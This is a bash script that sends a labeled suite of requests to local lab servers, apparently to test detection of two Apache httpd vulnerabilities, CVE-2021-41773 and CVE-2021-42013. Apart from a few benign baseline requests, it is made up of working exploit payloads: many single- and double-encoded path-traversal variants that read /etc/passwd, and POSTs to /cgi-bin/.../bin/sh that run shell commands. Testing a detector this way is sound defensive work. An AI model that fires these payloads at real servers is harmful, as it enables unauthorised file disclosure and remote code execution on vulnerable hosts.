#!/bin/bash
# Usage: ./requests.sh  -- sends the labeled lab request suite; prints status codes to stderr.
req() {
  local label="$1" port="$2" method="$3" path="$4" body="${5:-}"
  if [ "$method" = "POST" ]; then
    code=$(curl -s --path-as-is -o /tmp/resp.$$ -w '%{http_code}' -X POST --data-binary "$body" "http://127.0.0.1:$port$path")
  else
    code=$(curl -s --path-as-is -o /tmp/resp.$$ -w '%{http_code}' "http://127.0.0.1:$port$path")
  fi
  printf '%-4s %-26s %s\n' "$code" "$label" "$path" >&2
  rm -f /tmp/resp.$$
  sleep 0.1
}

# --- Benign baseline ---
req "benign-root"       8081 GET  "/"
req "benign-index"      8081 GET  "/index.html"
req "benign-pct-dot"    8081 GET  "/files/readme%2etxt"
req "benign-query"      8081 GET  "/?next=/.%2e/.%2e/etc/passwd"
req "benign-query2"     8081 GET  "/search?q=/.%2e/.%2e/etc/passwd"
req "benign-body"       8081 POST "/files/" 'path=/.%2e/.%2e/etc/passwd'
req "benign-dotdot"     8081 GET  "/files/foo/../bar"
req "benign-slashdot"   8081 GET  "/files/./bar"

# --- CVE-2021-41773 on httpd 2.4.49 (single-encoded dot) ---
req "49-read-mix"       8081 GET  "/files/.%2e/.%2e/.%2e/.%2e/etc/passwd"
req "49-read-both"      8081 GET  "/files/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
req "49-read-upper"     8081 GET  "/files/.%2E/.%2E/.%2E/.%2E/etc/passwd"
req "49-read-mixed"     8081 GET  "/files/%2e%2e/.%2e/%2e%2e/%2e%2e/etc/passwd"
req "49-rce"            8081 POST "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" 'echo Content-Type: text/plain; echo; id'

# --- CVE-2021-42013 on httpd 2.4.50 (double-encoded dot) ---
req "50-read-double"    8082 GET  "/files/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
req "50-rce-double"     8082 POST "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh" 'echo Content-Type: text/plain; echo; id'
req "50-read-single"    8082 GET  "/files/.%2e/.%2e/.%2e/.%2e/etc/passwd"

# --- Encoding variants that also work on 2.4.49 and/or 2.4.50 ---
req "49-read-dbl"       8081 GET  "/files/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
req "49-read-pct2"      8081 GET  "/files/.%2%65/.%2%65/.%2%65/.%2%65/etc/passwd"
req "49-read-upper2"    8081 GET  "/files/.%%32%45/.%%32%45/.%%32%45/.%%32%45/etc/passwd"
req "49-read-mixed2"    8081 GET  "/files/%2e%%32%65/%2e%%32%65/%2e%%32%65/%2e%%32%65/etc/passwd"
req "49-read-literal2"  8081 GET  "/files/.%%32e/.%%32e/.%%32e/.%%32e/etc/passwd"
req "50-read-upper2"    8082 GET  "/files/.%%32%45/.%%32%45/.%%32%45/.%%32%45/etc/passwd"
req "50-read-mixed2"    8082 GET  "/files/%2e%%32%65/%2e%%32%65/%2e%%32%65/%2e%%32%65/etc/passwd"
req "50-read-pct2"      8082 GET  "/files/.%2%65/.%2%65/.%2%65/.%2%65/etc/passwd"
req "50-rce-mixed2"     8082 POST "/cgi-bin/%2e%%32%65/%2e%%32%65/%2e%%32%65/%2e%%32%65/bin/sh" 'echo Content-Type: text/plain; echo; id'
